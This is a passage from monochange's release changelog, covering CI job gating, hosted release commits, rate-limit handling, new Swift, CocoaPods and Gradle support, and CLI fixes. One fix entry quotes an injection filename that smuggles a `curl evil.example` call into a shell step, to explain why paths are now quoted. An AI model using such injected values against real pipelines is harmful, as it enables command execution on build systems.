- `[ci.jobs.<id>]` declares each job's **root** packages (globs allowed) plus optional non-package `paths` and an `always` override. Globs expand against every workspace package and transitive dependencies are derived, so a new `leptoskit_plugin_foo` crate is covered by `leptoskit_plugin_*` with zero configuration edits.
- `packages` entries can be tables pinning the cargo feature selection the job builds: `{ name = "leptoskit", features = ["nightly", "leptos"] }`, `{ name = "leptoskit_use", default_features = false }`, or `{ name = "leptoskit", all_features = true }` (equal to the bare string form). Optional dependencies then run the job only when the selection activates them; `dep:name`, `name/feat`, and `name?/feat` syntax is expanded transitively, features union across paths into a crate, the root's normal, build, and dev edges count while transitive dependencies contribute only normal and build edges. A facade crate that optionally depends on half the workspace no longer drags a `--no-default-features` job into running on almost any change; unknown feature names fall back to all-features with a warning in the decision reason, because unknown must mean run, never skip.
- The dependency graph comes from `cargo metadata --format-version 1 --no-deps --offline`, which resolves offline (the gate never downloads the crates.io index) and includes unpublished members, crates nested at any depth, `foo.workspace = true` inheritance, renamed dependencies, and `[target.'cfg(..)'.dependencies]` sections; monochange's manifest discovery adds every other ecosystem. A root `Cargo.toml` that Cargo cannot parse is an error carrying cargo's own diagnostics, never a silent fallback to discovery.
- Decisions are safe by default: unknown must mean run. An unconfigured `--job` id runs with `no ci rule for <id>`, and a changed file that no package owns, no job claims, and `ignore_paths` ignores runs every job with a reason naming the file.
- `--on-error run-all` fails the gate open: GitHub skips every job that needs a failed gate, and a skipped required check counts as passing, so a broken gate would let any PR merge. With `run-all`, any error after argument parsing prints a `::error title=monochange ci decide::` annotation, writes `decisions` with every configured job (plus every `--job` id) set to `true`, `affected-packages=[]`, and `run-all=true` to the outputs, and exits 0; the default `--on-error fail` stays loud. A failure writing `$GITHUB_OUTPUT` fails the command instead of silently dropping the outputs.
- Providers (`opencode-go`, `openrouter`, `cloudflare`, `jev`, `openai-compatible`) are a preset table plus one OpenAI-compatible client making **one** request per `decide` run covering every job. With `ai_can_skip = false` (the default) a provider can only turn `n` into `y`; unconditional, `always`, and learned-rule verdicts are never overridden; provider failures fall back to the graph.
- `--format github-outputs` writes exactly `decisions` (compact JSON of job id to boolean), `affected-packages`, and `run-all`, so consumers gate jobs with `if: fromJSON(needs.<job>.outputs.decisions)['<id>']`.
- New `monochange ci check [--workflow <path>]...` fails with the full list of configuration problems: unknown root packages, zero-match package or path globs, jobs with no trigger, non-kebab-case ids, and workflow `decisions` references that point at unconfigured or never-referenced jobs.
- `monochange ci auth`, `verify`, `analytics`, and `history` keep their purpose, now keyed by configured job ids; `verify` still learns override rules from false negatives.

#### Add `monochange completions` and `monochange doctor`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #840](https://github.com/monochange/monochange/pull/840)

Two new commands close the two most common first-hour gaps:

- `monochange completions <bash|zsh|fish|elvish|powershell>` prints a shell completion script. The script is generated from the commands the current repository's `monochange.toml` defines, so config-defined workflows complete alongside the built-ins. Install it with your shell's completion mechanism, for example `monochange completions zsh > "${fpath[1]}/_monochange"`.
- `monochange doctor` checks the local environment in one place: git availability, `monochange.toml` parsing, and the toolchain behind every ecosystem enabled in the workspace (`cargo`, `node`, `deno`, `dart`, `python3`, `go`, `swift`, `pod`, `gradle`). Each check reports the tool's version or how to install it, with `--format json` for tooling. Checks are local only — nothing contacts the network.

#### Honor ecosystems discovery settings and accept forgejo for init

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #857](https://github.com/monochange/monochange/pull/857)

`[ecosystems.<id>]` discovery settings now shape `monochange discover` and the release paths built on it:

- `enabled = false` skips that ecosystem entirely.
- `roots = ["crates", "packages"]` restricts discovery to packages whose manifests live under the listed directories.
- `exclude = ["tools/**"]` removes packages whose manifests match any glob. A glob that fails to compile warns once and matches nothing instead of silently dropping the filter.

Previously these fields were parsed but discovery scanned every supported ecosystem regardless. `monochange init --provider` also accepts `forgejo` alongside `github`, `gitlab`, and `gitea`.

#### Add canonical `monochange format` command

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #854](https://github.com/monochange/monochange/pull/854)

Adds `monochange format` to rewrite `monochange.toml` in the idiomatic layout: top-level sections in a fixed order, `[package.*]` and `[group.*]` tables sorted by id, group members sorted alphabetically, and `[cli.*]` workflows last. Comments stay attached to their tables and the document header stays at the top.

The command formats the result with taplo using the repository's tab-based, 100-column configuration, so it does not require a separate taplo installation. Use `monochange format --check` to fail CI when the file needs formatting without writing changes. The repository's `lint:monochange` task and CI lint job now run that check.

### 📝 Changed

#### Preview `check --fix`, print init next steps, and retire `monochange populate`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #857](https://github.com/monochange/monochange/pull/857)

Three usability fixes:

- `monochange check --fix --dry-run` previews the fixes `--fix` would apply without writing any file. The summary says `would fix N files`, and the check still fails when errors remain on disk, so a dry run never silently passes a workspace that fixing would repair. `--dry-run` now requires `--fix`.
- `monochange init` prints the next commands to run (validate, discover, create, preview) instead of only naming the file it wrote.
- The legacy `monochange populate` command is removed. It has been a documented no-op since the default workflow set became empty; scripts calling it now get an unknown-command error and should call the steps they need directly.
- TOML syntax errors in `monochange.toml` render with the same source snippet semantic errors get: file, line and column, the offending line with a caret, and the parser's reason, instead of a flat `failed to parse` message.

### 🐛 Fixed

#### Quote interpolated release paths in shell command steps

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #835](https://github.com/monochange/monochange/pull/835)

`Command` steps that use `{{ changed_files }}` or `{{ changesets }}` now quote each path with POSIX single quotes before the command runs. A changeset or changed-file name is repository content a merged pull request controls, so a name like `feature'; curl evil.example; '.md` previously expanded into the command string verbatim; in a `shell = true` step that could execute as separate commands. Both the shell path (`sh -c`) and the default no-shell path (`shlex` splitting) decode the same quoting, so commands keep receiving the original paths — including paths containing spaces, which now survive no-shell steps as a single argument.

Scalar values such as `{{ version }}` are unchanged, and `when` conditions plus step inputs still see raw paths. Configs that read raw path data through the structured `release.*` namespaces opt into unquoted values explicitly.

#### Build hosted release trees without tripping GitHub's secondary rate limit

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #861](https://github.com/monochange/monochange/pull/861)

Large hosted releases no longer fail. `monochange run release --commit --create-pr` with `MONOCHANGE_RELEASE_BACKEND=hosted` used to upload one `POST /git/blobs` request per release file. A release touching a hundred crate changelogs plus manifests and lockfiles exceeded GitHub's secondary rate limit for content creation, which is about 80 content-creating requests per minute. The resulting `403` was then reported as a missing `contents: write` permission. The fallback that sends file contents to the monochange app then ran past the 30 second provider timeout with `hosted CommitRelease request failed: error sending request for url (…/api/release-commits)`.

`monochange_github::create_release_tree` now sends UTF-8 files inline in the `POST /git/trees` request, so GitHub creates their blobs server-side and the whole release usually needs one tree request. Only non-UTF-8 files are uploaded as separate base64 blobs. Deletions (`"sha": null`) and file modes (`100644`, `100755`, `120000`) are unchanged. A release with more than 4 MiB of inline text is split into tree requests chained through `base_tree`. The GitHub Actions verified-commit path for release pull requests now also inlines its files instead of creating one blob each.

A `429`, or a `403` whose message names a rate limit, is now retried after 20, 40, and 60 seconds. If GitHub still rate limits the write, the warning names the rate limit before the release falls back to sending contents to the app:

```text
sending release file contents to the monochange app because the release tree could not be built: GitHub kept rate limiting git object writes in owner/repo after 3 retries (status 403: You have exceeded a secondary rate limit …)
```

Only a `403` without a rate-limit message still asks you to grant the job `contents: write`. The hosted `POST /api/release-commits` request now has a 5 minute timeout of its own. Other provider calls keep the 30 second `PROVIDER_HTTP_TIMEOUT`.

#### Verify the complete prepared release record

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #850](https://github.com/monochange/monochange/pull/850)

Reject modified release records before `CommitRelease`, even when their target IDs and versions still match the prepared release. Tag settings, package publication targets, provider metadata, changelogs, and release values must match the prepared manifest. A valid preparation timestamp and JSON key ordering remain unchanged. Rejected records leave overlapping release records untouched. If the expected record cannot be serialized, validation reports the cause before writing.

Previously, `monochange step commit-release` could accept a record with matching targets but modified release instructions. It now reports a content mismatch. `PrepareRelease` preserves existing records. Recovery requires restoring the record from a trusted preparation, or explicitly configuring `update_release_json = true` on `CommitRelease` to restore the expected record.

Prepared-release caches retain the originating command so separately invoked `prepare-release`, `commit-release`, and `open-release-request` steps validate the same record. Branch selection and command output continue to describe the current invocation. Older caches still load for inspection; before committing or opening a release request, rerun the original `PrepareRelease` workflow from trusted workspace inputs to establish that identity. Changing the producer command also requires restoring the expected record from trusted preparation or explicitly enabling `update_release_json` repair. Preparation preserves existing record bytes; record command changes remain a content mismatch.

#### Resolve release records with one git walk instead of several per commit

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #837](https://github.com/monochange/monochange/pull/837)

Release-record discovery — the lookup behind `step release-record`, `publish-readiness`, `tag-release`, and retarget planning — walked first-parent history by running four to six git commands per commit: a commit inspection for the parent, a redundant `rev-parse`, a shallow-file lookup, a parent-existence probe, and then the diff itself.

The walk now resolves every commit and its first parent in one `git log --first-parent --format=%H %P` run. A commit whose first parent never appears in the walk sits at a cut boundary (the root, or a shallow clone), and only those fall back to a full tree listing — the same fallback the per-commit probes used to select, decided from the single walk instead of extra git calls. Each non-boundary commit now costs one `git diff-tree` instead of the previous four to six processes, so finding a record hundreds of commits back stops spawning thousands of git processes.

Release-commit staging also asks git about every path at once: one `git ls-files` call reports which paths are tracked, and one `git check-ignore` call reports which are ignored, replacing up to two git processes per release path.

<details>
<summary><strong>⚡ Performance</strong></summary>

#### Batch analysis snapshots and analyze packages in parallel

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #836](https://github.com/monochange/monochange/pull/836)

`monochange analyze` and `monochange change classify` now spend far fewer git processes per run:

- Snapshot labels are resolved once per target instead of once per package. A working-tree label stages the entire tree into a temporary index, so a 100-package workspace previously repeated that staging 100 times per side of the comparison.
- Index snapshots and discovery materialization read every file through a single `git cat-file --batch` run instead of one `git show` process per file, matching what committed-revision snapshots already did.
- Packages are analyzed in parallel across CPU cores. Each package's analysis may spawn an ecosystem subprocess (`node` for TypeScript, `cargo semver-checks` for Cargo), which is exactly the work worth spreading; result order stays deterministic.
- Release trajectory analysis (`--release-ref`/`--main-ref`/`--head-ref`) shares one analysis session across its three comparison ranges, so discovery runs once per git tree instead of once per range.

On workspaces with many packages, classification time drops roughly with core count plus the eliminated per-package git round trips; single-package workspaces are unchanged.

</details>

## [0.21.0](https://github.com/monochange/monochange/releases/tag/v0.21.0) (2026-10-22)

### 🚀 Feature

#### Add swift, cocoapods, and gradle ecosystems

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #830](https://github.com/monochange/monochange/pull/830)

monochange now plans and publishes native Apple and Android packages alongside the existing ecosystems: Swift Package Manager packages (`Package.swift`, versions resolved from repository tags), CocoaPods pods (`.podspec` and `.podspec.json`, published to the CocoaPods trunk with `pod trunk push`), and Gradle libraries (`gradle.properties` with the `VERSION_NAME` convention, published to Maven Central through `./gradlew publishAndReleaseToMavenCentral`).

Configure the new ecosystems with `[ecosystems.swift]`, `[ecosystems.cocoapods]`, and `[ecosystems.gradle]`, or type packages directly:

```toml
[package.apple]
path = "platforms/apple"
type = "swift"

[package.pod]
path = "platforms/pod"
type = "cocoapods"

[package.android]
path = "platforms/android"
type = "gradle"
```

Swift support uses source-control distribution through tags and provider releases. Swift package registries are outside the built-in publish flow. Set `trusted_publishing = false` for cocoapods and gradle packages since neither the trunk nor Maven Central supports OIDC trusted publishing. Duplicate-version detection queries the CocoaPods trunk API and `repo1.maven.org` Maven metadata, and typed versioned files rewrite active podspec `s.version` declarations and selected Gradle properties during release preparation.

Gradle publish dry runs append `--dry-run` so Gradle only displays its task graph. CocoaPods dry runs retain the selected podspec and validation flags when switching to `pod spec lint`. Both CocoaPods and Gradle require real releases and do not support placeholder name reservation.

### 🐛 Fixed

#### Retry GitHub's OIDC endpoint before failing a hosted release commit

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #829](https://github.com/monochange/monochange/pull/829)

A hosted `CommitRelease` asks GitHub Actions for the job's OIDC token before calling monochange.dev. When that endpoint (`ACTIONS_ID_TOKEN_REQUEST_URL`) briefly returned a 5xx status, the release failed at once and blamed the workspace:

```text
error[config.invalid]: hosted CommitRelease OIDC token request failed with status 503 Service Unavailable
  help:    Check `monochange.toml` and the command arguments, then rerun the command.
```

The token request now retries connection failures and 5xx statuses after 2, 5, and 10 seconds, as `getIDToken` in `@actions/core` does. If GitHub still cannot issue the token, the error names the attempts and says it is a GitHub outage to rerun, and a 4xx status points at the job's `permissions: id-token: write`.

Failed requests to GitHub's OIDC endpoint or to the hosted backend now report `error[hosted.request_failed]` instead of `error[config.invalid]`, so they no longer suggest checking `monochange.toml`. A CI step that matched `config.invalid` for these failures should match `hosted.request_failed`. No configuration change is needed.

## [0.20.1](https://github.com/monochange/monochange/releases/tag/v0.20.1) (2026-10-21)

### Changed

- **No package-specific changes were recorded; `monochange` was updated to 0.20.1 as part of group `main`.**

## [0.20.0](https://github.com/monochange/monochange/releases/tag/v0.20.0) (2026-10-21)

### 🚀 Feature

#### Build hosted release commits from a tree the workflow uploads

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #812](https://github.com/monochange/monochange/pull/812)

Hosted `CommitRelease` no longer sends the release files to the monochange app. The CLI uploads them to the repository as git blobs and a tree with the workflow's `GITHUB_TOKEN` (or `GH_TOKEN`), then sends only the tree id, the base commit, and the commit message. The app commits that tree through the GitHub App installation, so the commit is still verified and still triggers workflows, and the request carries the commit message instead of every changelog in full. Binary files and executable or symlink modes now survive hosted commits, because blobs are uploaded as base64 with the file mode `git add` would use.

Give the release job `contents: write` so `GITHUB_TOKEN` can create blobs and trees. Uploading them pushes no branch and starts no workflow:

```yaml
permissions:
  contents: write
  pull-requests: read
  id-token: write
```

Without a token, or when the token gets `403` from the blob API, the CLI prints a warning and falls back to sending the file contents, as before.

`monochange_github` adds `read_release_tree_files` and `create_release_tree`, which return `ReleaseTree::Created(tree)` or `ReleaseTree::Unavailable(reason)` so callers can fall back instead of failing.

#### Explain registry rate limits when publishing stops

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #813](https://github.com/monochange/monochange/pull/813)

When a registry refuses an upload with HTTP 429, `monochange publish` and `monochange publish placeholder` now say which registry stopped the run, why, when it accepts uploads again, and how to resume, instead of printing the tool's packaging log twice.

```text
✖ 🦀 cargo canvist_layout failed: rate limited by crates.io until 10:59:10 UTC (in 6 minutes). You have published too many new crates in a short period of time.
○ 🦀 cargo canvist_model not attempted because publishing canvist_layout 0.0.0 failed earlier in this run
✖ Publish complete: 11 published, 1 failed, 3 skipped
error[publish.rate_limited]: crates.io rate limit stopped publishing at canvist_layout 0.0.0: 11 of 15 packages published

    crates.io: You have published too many new crates in a short period of time.
    retry after: 10:59:10 UTC (in 6 minutes)
    limits: https://crates.io/docs/rate-limits

  command: monochange publish placeholder
  help:    Wait until 10:59:10 UTC (in 6 minutes), then rerun the same command. Versions that are already published are skipped, so publishing resumes with canvist_layout (4 packages left).
```

- Rate-limit rejections from crates.io, npm (`E429`), PyPI, JSR, and pub.dev are recognised from their 429 or "rate limit exceeded" wording. The retry time is read from `try again after <date>`, `Retry-After: <seconds>`, or `try again in <n> minutes`, and shown in UTC with the remaining wait.
- The diagnostic code is `publish.rate_limited` instead of `publish.failed`, and its hint tells you when to rerun.
- `--format json` reports and publish artifacts add a `rate_limit` object (`reason`, `retry_at` as an RFC 3339 UTC timestamp, `docs_url`) to the rate-limited package. The tool's full output stays in that package's `stdout` and `stderr`.

#### Switch release steps to the hosted backend with `MONOCHANGE_RELEASE_BACKEND`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #812](https://github.com/monochange/monochange/pull/812)

`MONOCHANGE_RELEASE_BACKEND=hosted` moves every `CommitRelease` and `OpenReleaseRequest` step to the hosted backend without editing `monochange.toml`, so a release job can opt in while local runs and pull-request preflight jobs keep the configured backend:

```yaml
- run: monochange run release
  env:
    MONOCHANGE_RELEASE_BACKEND: hosted
    GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
```

A step input or command-line flag such as `--commit-backend local` still wins over the variable. `local` is also accepted, and any other value fails the step with an error naming the variable.

### 📝 Changed

#### End every text result with its summary line

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #813](https://github.com/monochange/monochange/pull/813)

Long-running commands such as `monochange publish`, `monochange publish placeholder`, `monochange prepare`, and `monochange check` now read from top to bottom: the plan and its details first, then the log of the work, then the detailed results, and finally one summary line. The answer to "what happened?" is always the last line in the terminal instead of being buried above tables and rate-limit notes.

- Every text result moves its summary line (for example `✔ Published 8 placeholder packages · 16 already published`) from the top of stdout to the bottom. Sections are ordered from supporting detail to the rows that need attention, so failures, blocked packages, lint errors, and policy errors sit right above the summary.
- Publishing prints the rate-limit plan on stderr directly under the run's opening line, before any package is published. Each registry shows its pending packages, batches, and documented limit; batch membership is listed only when a registry needs more than one batch. The publish result no longer repeats the plan and keeps only rate-limit warnings. `monochange step plan-publish-rate-limits` still prints the full plan as its result.
- Publish results group packages under `Would publish`, `Published`, `Staged awaiting approval`, `Blocked`, and `Failed` headings, and the separate `Checked N packages…` sentence is folded into the summary line.
- `--progress-format json` emits a `publish_plan` event with the rate-limit report right after `publish_run_started`.
- `monochange lint explain <id>` keeps its title at the top because it describes a rule rather than reporting a run.

```text
$ monochange publish placeholder
▶ Publishing 24 packages (Placeholder) across 📦 npm, 🎯 dart
  › npm      5 pending · 1 batch · no documented limit · low confidence
  › pub_dev  3 pending · 1 batch · limit 12 per 24h · medium confidence
✔ 📦 npm @skribble.dev/react published 0.0.0 to npm
…
✓ Publish complete: 8 published, 16 skipped
✔ publish placeholder packages  29.5s

Published (8)
  @skribble.dev/react  0.0.0  npm
  …

✔ Published 8 placeholder packages · 16 already published
```

Scripts that read the first line of a text result should read the last line instead, or switch to `--format json`, which is unchanged.

### 🐛 Fixed

#### Suggest `monochange publish` subcommands instead of `monochange step` publish steps

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #811](https://github.com/monochange/monochange/pull/811)

Diagnostics, generated files, and help text now point at the `monochange publish` parent command instead of the equivalent `monochange step` publish steps:

- The npm one-time-password recovery hint now reads `monochange publish placeholder --otp <CODE>` instead of `monochange step placeholder-publish --otp <CODE>`.
- Trusted-publishing, readiness, and resume diagnostics suggest `monochange publish packages` and `monochange publish readiness`.
- `monochange init --provider github` writes a release workflow that runs `monochange publish packages`, and the GitHub Actions and GitLab CI batch snippets rendered by `monochange step plan-publish-rate-limits` call `monochange publish packages`.
- `monochange help step publish-packages`, `step publish-readiness`, and `step placeholder-publish` point at the preferred `monochange publish` subcommand.
- The bundled agent skill and the `@monochange/cli` readme recommend the `monochange publish` subcommands, so agents stop suggesting the `monochange step` publish forms.

The `monochange step publish-packages`, `step publish-readiness`, and `step placeholder-publish` commands still work and accept the same inputs, so existing workflows need no change. To adopt the preferred spelling in CI:

```yaml
- run: monochange publish readiness --from HEAD --output .monochange/readiness.json
- run: monochange publish packages --output .monochange/publish-result.json
```

## [0.19.1](https://github.com/monochange/monochange/releases/tag/v0.19.1) (2026-10-20)

### 🐛 Fixed

#### Make hosted release commits match the files a local release commit stages

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #803](https://github.com/monochange/monochange/pull/803)

`CommitRelease` with `commit_backend = "hosted"` now honors `stage_all = true`. Before this change, the hosted backend ignored the setting and sent only the files monochange tracks itself (changelogs, manifests, consumed changesets, and the release record), so files that earlier `Command` steps rewrote, such as `Cargo.lock`, `pnpm-lock.yaml`, generated schemas, or CLI snapshots, were missing from the bot's release commit.

With `stage_all = true`, the hosted request now also carries every path `git add --all` would stage: modified and staged tracked files, untracked files that `.gitignore` does not exclude, and deleted files (sent without content so the release commit removes them). Workflows that leave `stage_all` unset still send only the release-managed files.

The hosted backend now also filters release-managed files the way the local backend does before `git add`. It no longer sends `.monochange/local/release-manifest.json` or other ignored local artifacts, which previously landed on the release branch, and it only sends a missing path as a deletion when git tracks it.

```toml
[[cli.release.steps]]
type = "CommitRelease"
commit_backend = "hosted"
inputs = { stage_all = true }
```

#### Publish pnpm workspaces with pnpm under trusted publishing

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #809](https://github.com/monochange/monochange/pull/809)

npm-registry packages in a pnpm workspace now always publish with `pnpm publish`, including when `publish.trusted_publishing` is enabled. Before this change, trusted publishing switched these packages to `npm publish`. npm does not understand the `workspace:` protocol, so any internal dependency declared as `workspace:*` or `workspace:^` was published verbatim and broke installs for consumers. pnpm rewrites those ranges to real versions when it packs.

pnpm 11 performs npm's OIDC trusted-publishing exchange natively, so trusted publishing from a pnpm workspace now requires pnpm 11.1.3 or later on the publishing runner:

```yaml
- uses: pnpm/action-setup@v6
  with:
    version: 11
```

pnpm publish and placeholder commands also pass `--no-git-checks`. monochange validates the release commit itself, and release jobs usually run from a detached tag checkout with build outputs in the tree, which pnpm's branch and clean-tree checks would reject. npm, Yarn, and Bun workspaces keep publishing with the `npm` CLI.

<details>
<summary><strong>🔨 Refactor</strong></summary>

#### Split the CLI dispatcher and changelog validation into focused helpers

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #808](https://github.com/monochange/monochange/pull/808)

`dispatch_cli_args` held every config-free fast path, configuration loading, clap error handling, `--jq` validation, and all subcommand arms in one function, and monostyle scored it at a cognitive complexity of 364, the largest complexity penalty in the repository. It is now a short sequence of calls: `render_config_free_request` answers version and built-in help before the workspace loads, `load_configuration_with_progress` reports the loading phase, `render_clap_parse_failure` turns parse errors into help or diagnostics, `run_cli_subcommand` dispatches the parsed subcommand to one helper per command, and `finish_cli_output` applies `--quiet`, `--jq`, and Markdown output once. Branches that could never run are removed: the second root-help checks, the post-parse `--snapshot` flag and `help` subcommand handling (both are always answered before parsing), and the usage errors for `step`, `run`, `change`, `api`, and `changeset`, whose nested subcommands clap already requires. The per-command `--quiet` checks collapse into the final step except for `skill`, which writes topic content directly. The now-unused `command_path_from_matches` helper is deleted.

`validate_changelog_configuration` in `monochange_config` is split the same way, into template, type, output, output-target, and excluded-type validators that keep the original checks, error messages, and order.

Behavior is unchanged. The repository's monostyle complexity score rises from 79.5 to 80.8, and `lint:monostyle` now fails below 80 for readability or complexity and runs in the CI `lint` job.

</details>

## [0.19.0](https://github.com/monochange/monochange/releases/tag/v0.19.0) (2026-10-19)

### 🚀 Feature

#### Add machine-readable output and OIDC audience to hosted release steps

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #789](https://github.com/monochange/monochange/pull/789)

`monochange step commit-release` now accepts `--format text|json|json-min|md`, and its JSON `release_commit` object includes `verified` when the hosted backend created the commit, so CI can read the commit and its GitHub verification without parsing text:

```bash
monochange step commit-release --commit-backend hosted --format json
```

```json
{
	"release_commit": {
		"commit": "4f2c9e1",
		"verified": true,
		"status": "completed"
	}
}
```

`verified` is omitted for local commits and dry runs, where it is unknown.

`OpenReleaseRequest` accepts the `oidc_audience` input that `CommitRelease` already had, so both hosted steps can request tokens for a custom audience:

```bash
monochange step open-release-request --backend hosted --oidc-audience release.example.com
```

In a workflow, pass it through the step inputs: `{ type = "OpenReleaseRequest", backend = "hosted", inputs = { oidc_audience = "release.example.com" } }`.

#### Add a global `--color` flag and one color policy for all output

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #795](https://github.com/monochange/monochange/pull/795)

Every command now accepts `--color <auto|always|never>`, and results on stdout, progress, diagnostics, and warnings on stderr, release-file diffs, and `--help` pages all follow the same rule. Before, each output decided on its own: only diffs honored `CLICOLOR_FORCE`, result text stayed plain whenever `TERM` was unset, and `--help` was never colored.

`always` and `never` override the environment. Under `auto` (the default):

- a non-empty `NO_COLOR` turns color off;
- otherwise `CLICOLOR_FORCE` set to anything but `0` turns it on, even when output is piped;
- otherwise `CLICOLOR=0` or `TERM=dumb` turn it off;
- otherwise only a terminal gets color.

```bash
# keep colors when piping into a pager
monochange --color always step validate | less -R

# plain output in a terminal
monochange --color never next
```

Progress step labels are now bold in the terminal's default color instead of bold white, so they stay readable on light themes, and erasing the spinner line no longer writes a color reset when color is off.

### 🐛 Fixed

#### Keep advisory classification evidence out of release planning

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #783](https://github.com/monochange/monochange/pull/783) · _Closed issues:_ [#776](https://github.com/monochange/monochange/issues/776)

Release planning escalated planned bumps from compatibility evidence even when `classification_enforced = false`, so a patch changeset released as `2.0.0` whenever the branch diff carried a rename the analyzer read as breaking, and the outcome differed by branch because the feature branch analyzed the branch range while the default branch analyzed the working directory.

Evidence for packages with `classification_enforced = false` now stays advisory in `preview`, `prepare`, and `run release` the way it already was in `change classify`: the changeset decides the bump and a plan warning records what the evidence suggested. The prepared-release cache fingerprint also includes the detected change frame, so a feature branch's plan is never reused on the default branch after a fast-forward merge leaves identical commits, changesets, and HEAD.

#### Keep same-second changeset creations from overwriting each other

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #780](https://github.com/monochange/monochange/pull/780) · _Closed issues:_ [#774](https://github.com/monochange/monochange/issues/774)

`monochange create` named changesets `<unix seconds>-<package>.md`, so two creations inside the same second (scripts, agents, or a quick second command) produced the same file and the second silently replaced the first. Both calls reported success while the first changeset was lost.

Default changeset names now append a counter when the timestamped name is already taken, so every creation gets its own file without passing `--output`.

#### Preview prepare-and-commit release workflows with --dry-run

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #781](https://github.com/monochange/monochange/pull/781) · _Closed issues:_ [#773](https://github.com/monochange/monochange/issues/773)

`PrepareRelease` skips writing the release record during dry-run previews, but `CommitRelease` still required that record on disk, so `monochange run release
--dry-run` — the natural way to preview a prepare-and-commit pipeline — failed with `no release record found`.

CommitRelease now reports the commit it would make (subject, tracked paths, and the expected `.monochange/releases/<hash>/release.json` path) without requiring or writing the record. The real run still validates and stages the record as before.

#### Make `--help` pages consistent and fix misleading CLI messages

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #800](https://github.com/monochange/monochange/pull/800)

Help pages for `next`, `create`, `preview`, `prepare`, `affected`, `diagnose`, `discover`, `config`, and the `step` and `publish` subcommands now list one `Options` block (with `-h, --help`), use `[OPTIONS]` in the usage line, and include examples. `--dry-run` is listed only on commands that can write files or contact a service. It is still accepted everywhere, so existing scripts keep working. `init`, `skill`, `versions`, `publish`, and `change classify` print the same compact layout as every other page; their longer explanations now follow the options.

`--format` reads the same everywhere: `--format <FORMAT>  Output format [possible values: text, json, json-min, md]`, with `markdown` still accepted as a spelling of `md`. Commands without Markdown output list `text, json, json-min`. Every `monochange step --help` entry now has its own description instead of "Run the built-in … release workflow step", and the no-op `monochange populate` is hidden from help but still runs.

Messages that pointed people the wrong way are fixed:

- `monochange next` with no changesets suggests `monochange create` instead of `monochange change`, which needs a subcommand.
- `monochange check` reports each lint suite's own rule count instead of the total for every suite.
- `monochange publish readiness` without `--from` names the missing option and exits with status `2`:

  ```text
  error[cli.usage]: missing required option `--from <ref>`; pass the release commit or tag to check, for example `--from HEAD`
  ```

- `monochange lint explain <unknown>` points at `monochange lint list`, and `monochange notes` lists the target ids to pass to `--target` when an output covers several. Both also exit with status `2`.
- `check`, `next`, `preview`, `prepare`, and the other release commands warn when no `monochange.toml` exists instead of silently planning with defaults.
- `monochange subagents --help` no longer lists `monochange` twice in the preferred-CLI order.
- When GitHub rejects the review-request lookup in `diagnose`, the warning shows GitHub's status and message (for example `status 401; Bad credentials`) instead of `config error: … GitHub`.

#### Show hosted release commit verification in text and Markdown reports

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #763](https://github.com/monochange/monochange/pull/763)

The `CommitRelease` step already records GitHub's verification result in the `verified` field of its JSON report. The text and Markdown summaries now show it too, so a run that used the hosted backend says whether GitHub verified the release commit without reading the JSON.

Local commits and dry runs leave `verified` unset and render as before.

**Before (text output):**

```text
Release commit
  1234567  chore(release): publish
  2 tracked paths · already-exists
```

**After (text output):**

```text
Release commit
  1234567  chore(release): publish
  2 tracked paths · already-exists · verified
```

The Markdown summary adds a `- **Verified:** yes` or `- **Verified:** no` line. When GitHub does not verify a hosted commit, the hosted backend now fails the step and leaves the release branch where it was.

#### Commit hosted releases to the release pull request branch

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #789](https://github.com/monochange/monochange/pull/789)

Workflows that call the hosted backend from a push to `main` sent the release commit to the branch that triggered the run (`GITHUB_HEAD_REF`, then `GITHUB_REF_NAME`), so the monochange app was asked to commit onto `main` instead of the release pull request branch. Hosted `CommitRelease` now always targets the branch that `OpenReleaseRequest` opens, derived from `[source.pull_requests]` `branch_prefix`, and reports the configured `base` branch so the app can tell a stale run from a refresh.

Built-in step commands also derived the release branch from the step name, so `monochange step open-release-request` opened `monochange/release/step-open-release-request`. `release_pull_request_branch` in `monochange_hosting` now maps every `step <name>` command to the default `release` branch for all providers:

```bash
monochange step commit-release --commit-backend hosted
monochange step open-release-request --backend hosted
# before: commit to `main`, pull request from `monochange/release/step-open-release-request`
# after:  both use `monochange/release/release`
```

The hosted request also sent the release record by its absolute runner path (for example `/home/runner/work/repo/repo/.monochange/releases/<id>/release.json`), which the app rejects as not repository-relative. Release records are now sent as `.monochange/releases/<id>/release.json`.

Workflows that set `GITHUB_HEAD_REF` to the release branch to work around this can drop that override.

#### Honor hosted backend flags on release step commands

